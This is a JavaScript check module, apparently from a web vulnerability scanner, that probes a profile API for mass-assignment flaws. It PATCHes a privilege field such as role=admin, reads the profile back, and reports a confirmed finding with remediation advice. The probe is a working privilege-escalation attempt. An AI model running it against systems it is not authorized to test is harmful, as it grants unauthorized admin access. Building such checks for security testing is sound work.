'use strict';

/**
 * Mass assignment / auto-binding.
 *
 * The class is trivial to test and consistently pays: send the field the UI
 * never offers (`role`, `isAdmin`, `verified`, `balance`) and see whether the
 * model binds it. The proof is a read-back through the same token, not the
 * write response, because a handler can echo the body without persisting it.
 */
module.exports = {
  id: 'mass-assignment',
  name: 'Mass assignment privilege escalation',
  category: 'Access control',
  severity: 'High',
  description: 'Reads the current profile, PATCHes an undeclared privilege field onto it, then reads it back. A persisted value the caller was never allowed to set means the request body is being bound to the model without an allow-list.',
  tags: ['mass-assignment', 'api', 'access-control', 'privesc'],
  params: [
    { name: 'path', label: 'Profile endpoint', default: '/api/profile', placeholder: '/api/v1/users/me' },
    { name: 'method', label: 'Write method', default: 'PATCH', placeholder: 'PATCH' },
    { name: 'auth', label: 'Authorization header', default: 'Bearer alice-lab' },
    { name: 'field', label: 'Privilege field', default: 'role', placeholder: 'role' },
    { name: 'value', label: 'Privilege value', default: 'admin', placeholder: 'admin' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/api/profile');
    const method = String(ctx.params.method || 'PATCH').toUpperCase();
    const auth = String(ctx.params.auth || '');
    const field = String(ctx.params.field || 'role');
    const value = String(ctx.params.value || 'admin');
    const headers = auth ? { Authorization: auth } : {};

    const before = await ctx.http(path, { headers });
    if (!before.ok) { ctx.log(`baseline read failed: ${before.error}`); return; }
    if (before.status !== 200) { ctx.log(`baseline read → ${before.status}; the token may not be valid`); return; }
    const beforeProfile = parseProfile(before.body);
    if (!beforeProfile) { ctx.log('baseline response is not a JSON profile'); return; }
    ctx.log(`baseline ${field}=${JSON.stringify(beforeProfile[field])}`);
    if (String(beforeProfile[field]) === value) {
      ctx.log(`the field is already ${value}; nothing to escalate`);
      return;
    }

    const write = await ctx.http(path, { method, headers, body: { [field]: value } });
    if (!write.ok) { ctx.log(`write failed: ${write.error}`); return; }
    ctx.log(`${method} ${path} → ${write.status}`);

    const after = await ctx.http(path, { headers });
    if (!after.ok || after.status !== 200) { ctx.log('read-back failed'); return; }
    const afterProfile = parseProfile(after.body);
    if (!afterProfile) { ctx.log('read-back is not a JSON profile'); return; }
    ctx.log(`after ${field}=${JSON.stringify(afterProfile[field])}`);
    if (String(afterProfile[field]) !== value) return;

    ctx.finding({
      severity: 'High',
      title: `Mass assignment: ${field}=${value} persisted through ${method} ${path}`,
      endpoint: after.url,
      param: field,
      payload: JSON.stringify({ [field]: value }),
      confidence: 'confirmed',
      evidence: {
        method,
        before: beforeProfile,
        after: afterProfile,
        writeStatus: write.status,
        field,
        value,
      },
      remediation: 'Bind request bodies to an explicit allow-list (DTO / serializer with declared fields) and never pass the raw body to an ORM update; treat role, owner and verification fields as server-controlled.',
    });
  },
};

function parseProfile(body) {
  try {
    const json = JSON.parse(String(body || ''));
    if (json && typeof json === 'object') {
      if (json.profile && typeof json.profile === 'object') return json.profile;
      if (json.user && typeof json.user === 'object') return json.user;
      return json;
    }
  } catch (_) { /* not JSON */ }
  return null;
}